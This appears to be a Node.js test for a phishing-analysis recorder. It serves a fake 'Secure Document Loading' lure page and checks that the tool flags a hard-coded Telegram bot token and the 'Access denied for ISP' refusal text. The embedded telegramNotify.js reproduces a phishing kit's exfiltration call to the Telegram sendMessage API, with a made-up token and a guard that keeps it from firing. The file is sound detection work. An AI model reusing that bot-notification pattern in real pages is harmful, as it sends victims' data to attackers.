'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A kit that keeps its Telegram bot in the code it loads, and refuses a visit by its network. A real page (a "secure document"
// lure) loaded telegramConfig.js (the bot's token and chat) and telegramNotify.js (a call to the bot API), asked an IP service for the
// visitor's network and showed "Access denied for ISP: <network>"; the case said "clear", with no finding.
// Page (loopback): two module scripts of that shape with a made-up token, and the refusal shown as text.
// Expected: a bot-endpoint-in-code event for each script (the bot's number and chat from the config, the API address and method from the
// other), the token in no event; a lure-text-detected event of the family visit-refused; the findings "Code loaded by the page holds a
// Telegram bot's token (bot ..., chat ...)" and "The page on ... refused this visit by its network"; the case verifies. Made up.
const assert = require('node:assert'); const http = require('node:http'); const { spawn } = require('node:child_process');
const fs = require('node:fs'); const path = require('node:path'); const zlib = require('node:zlib');
const { verifyCase } = require('../lib/case-verifier');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const SECRET = 'AAF' + 'q7Zk2_fwrTestOnlyNotARealTokenx'.padEnd(32, 'x'); const TOKEN = '7000000001:' + SECRET; assert.equal(SECRET.length, 35);
const CONFIG = '// telegramConfig.js\nexport const BOT_TOKEN = "' + TOKEN + '";\nexport const CHAT_ID = "7000000002";\n';
const NOTIFY = 'import { BOT_TOKEN, CHAT_ID } from "./telegramConfig.js";\nexport async function notifyTelegram(text) { if (!window.__never) return; await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, { method: "POST", body: JSON.stringify({ chat_id: CHAT_ID, text: text }) }); }\n';
const PAGE = '<!doctype html><html><head><title>Secure Document Loading</title></head><body><h1 id="h">Loading</h1><script type="module">import { notifyTelegram } from "./telegramNotify.js"; notifyTelegram("x"); document.getElementById("h").textContent = "Access Blocked"; const p = document.createElement("p"); p.textContent = "Access denied for ISP: test network limited"; document.body.appendChild(p);</script></body></html>';
const srv = http.createServer((q, s) => { if (q.url === '/telegramConfig.js') { s.setHeader('content-type', 'text/javascript'); return s.end(CONFIG); } if (q.url === '/telegramNotify.js') { s.setHeader('content-type', 'text/javascript'); return s.end(NOTIFY); } s.setHeader('content-type', 'text/html'); s.end(PAGE); });
srv.listen(0, () => {
  const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'bot-endpoint-code', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_LOAD_MS: '7000' }; delete env.FWR_LURE_STEPS; delete env.FWR_LURE_STEP_DIR; delete env.FWR_LURE_TYPE;
  const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
  const timer = setTimeout(() => { child.kill(); }, 280000);
  child.on('exit', async (code) => {
    clearTimeout(timer); srv.close();
    try {
      assert.equal(code, 0, 'the recorder run ended normally:\n' + log.slice(-2000)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
      const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const raw = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString(); const ev = raw.split('\n').filter(Boolean).map(JSON.parse);
      const found = ev.filter((e) => e.type === 'bot-endpoint-in-code'); const cfg = found.find((e) => /telegramConfig\.js$/.test(e.url)); const api = found.find((e) => /telegramNotify\.js$/.test(e.url));
      assert.ok(cfg && cfg.kind === 'Telegram bot' && cfg.bot_id === '7000000001' && cfg.chat_id === '7000000002' && cfg.token_in_code === true && cfg.artifact_id, 'the config script gives the bot and the chat: ' + JSON.stringify(found.map((e) => [e.url, e.bot_id, e.chat_id, e.token_in_code])));
      assert.ok(api && api.api_address_in_code === true && api.token_in_code === false && (api.methods || []).includes('sendMessage'), 'the other script gives the API address and the method: ' + JSON.stringify(api));
      assert.ok(!raw.includes(SECRET), 'the token is in no event'); const art = fs.readdirSync(path.join(dir, 'artifacts')).find((f) => f.startsWith(cfg.sha256)); assert.ok(art && fs.readFileSync(path.join(dir, 'artifacts', art), 'utf8').includes(SECRET), 'and is in the body kept as evidence');
      assert.ok(ev.some((e) => e.type === 'lure-text-detected' && (e.families || []).includes('visit-refused')), 'the refusal on the page is journaled: ' + JSON.stringify(ev.filter((e) => e.type === 'lure-text-detected').map((e) => e.families)));
      assert.ok(!ev.some((e) => e.type === 'network-request' && /api\.telegram\.org/.test(e.url || '')), 'the test page sent nothing to the bot');
      const M = require('../lib/case-model'); ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const es = mod.events || ev; const obs = M.deriveObservations(mod, es, M.extractIndicators(mod, es));
      const bot = obs.find((o) => o.id === 'bot-endpoint-in-code'); assert.ok(bot && bot.weight === 'notable' && bot.title === 'Code loaded by the page holds a Telegram bot\u2019s token (bot 7000000001, chat 7000000002)' && /No request to the bot was recorded/.test(bot.detail), JSON.stringify(bot && [bot.title, bot.detail]));
      const ref = obs.find((o) => o.id === 'visit-refused-by-page'); assert.ok(ref && /Access denied for ISP: test network limited/.test(ref.detail), JSON.stringify(obs.map((o) => o.id)));
      const v = await verifyCase(dir); assert.equal(v.valid, true, 'the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
      console.log(JSON.stringify({ ok: true, test: 'a bot address in loaded code, and a refusal by network', events: found.length }));
    } catch (e) { console.error(e && e.stack || e); process.exit(1); }
  });
});
